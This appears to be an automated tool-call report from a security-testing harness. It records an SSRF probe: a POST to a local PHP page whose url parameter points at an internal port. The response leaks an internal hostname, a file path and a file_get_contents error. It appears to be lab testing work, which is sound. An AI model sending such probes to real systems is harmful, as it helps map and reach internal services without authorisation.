# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssrf_error_leak_probe
- **Call ID**: 3Kujt42ADU4yNNgU87eI1y8Uv1F

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/nonexistent_path
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (302 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 52
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fnonexistent_path
[info] remote 127.0.0.1:8081 is open
[info] dns: 231ns, connect: 348.395µs, server: 18.843703ms, total: 20.009021ms
[info] response: HTTP/1.1 200 OK (body size: 802)
[info] request packet [size:302] saved to /home/djx/yakit-projects/temp/http-request-2818161080.txt
[info] response packet [size:1000] saved to /home/djx/yakit-projects/temp/http-response-623261489.txt
[info] response packet (1000 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:55:58 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 802

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/nonexistent_path): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/nonexistent_path" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.19.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
